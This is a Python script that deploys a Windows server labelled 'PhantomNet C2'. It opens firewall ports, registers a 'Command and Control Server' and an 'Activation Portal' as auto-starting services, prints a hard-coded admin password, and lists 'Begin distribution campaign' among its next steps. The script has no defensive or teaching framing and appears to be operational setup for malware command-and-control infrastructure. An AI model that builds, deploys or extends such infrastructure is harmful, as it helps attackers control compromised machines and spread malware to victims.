import os
import subprocess
import sys
import time

def run_command(command):
    """Run a system command and print its output."""
    print(f"Running command: {command}")
    result = subprocess.run(command, shell=True, capture_output=True, text=True)
    if result.returncode != 0:
        print(f"Error executing command: {command}")
        print(result.stderr)
        sys.exit(1)
    print(result.stdout)

def check_admin():
    """Check if the script is running as an administrator."""
    try:
        result = subprocess.run('net session', shell=True, capture_output=True, text=True)
        if result.returncode == 0:
            print("[✓] Running as Administrator")
        else:
            print("[✗] This script must be run as Administrator")
            input("Press any key to exit...")
            sys.exit(1)
    except Exception as e:
        print(f"Error checking admin privileges: {e}")
        sys.exit(1)

def main():
    print("=========================================")
    print("PhantomNet C2 - VPS Deployment Script")
    print("=========================================")
    print()

    check_admin()

    print("[1/8] Creating deployment directory...")
    deployment_dir = "C:\\PhantomNet"
    if not os.path.exists(deployment_dir):
        os.makedirs(deployment_dir)
    os.chdir(deployment_dir)

    print("[2/8] Installing Python dependencies...")
    run_command('pip install flask flask-sqlalchemy flask-cors cryptography qrcode pillow werkzeug')

    print("[3/8] Configuring Windows Firewall...")
    run_command('netsh advfirewall firewall add rule name="PhantomNet C2" dir=in action=allow protocol=TCP localport=8443')
    run_command('netsh advfirewall firewall add rule name="PhantomNet Portal" dir=in action=allow protocol=TCP localport=5000')
    run_command('netsh advfirewall firewall add rule name="PhantomNet C2 Out" dir=out action=allow protocol=TCP localport=8443')
    run_command('netsh advfirewall firewall add rule name="PhantomNet Portal Out" dir=out action=allow protocol=TCP localport=5000')

    print("[4/8] Creating Windows Services...")
    run_command('nssm install PhantomNetC2 "C:\\Python311\\python.exe" "C:\\PhantomNet\\c2_server_flask.py"')
    run_command('nssm install PhantomNetPortal "C:\\Python311\\python.exe" "C:\\PhantomNet\\activation_portal.py"')

    print("[5/8] Setting service descriptions...")
    run_command('nssm set PhantomNetC2 Description "PhantomNet Command and Control Server"')
    run_command('nssm set PhantomNetPortal Description "PhantomNet Activation Portal"')

    print("[6/8] Configuring service startup...")
    run_command('nssm set PhantomNetC2 Start SERVICE_AUTO_START')
    run_command('nssm set PhantomNetPortal Start SERVICE_AUTO_START')

    print("[7/8] Starting services...")
    run_command('nssm start PhantomNetC2')
    run_command('nssm start PhantomNetPortal')

    print("[8/8] Deployment complete!")
    print()
    print("=========================================")
    print("DEPLOYMENT SUMMARY")
    print("=========================================")
    print("C2 Server: http://localhost:8443")
    print("Portal: http://localhost:5000")
    print("Admin Panel: http://localhost:5000/admin/login")
    print("Admin Credentials: admin / phantom_admin_2024")
    print()
    print("Services Status:")
    run_command('sc query PhantomNetC2 | find "STATE"')
    run_command('sc query PhantomNetPortal | find "STATE"')
    print()
    print("=========================================")
    print("NEXT STEPS:")
    print("1. Configure domain and DNS")
    print("2. Set up SSL certificates")
    print("3. Configure reverse proxy")
    print("4. Test all functionality")
    print("5. Begin distribution campaign")
    print("=========================================")
    input("Press any key to exit...")

if __name__ == "__main__":
    main()
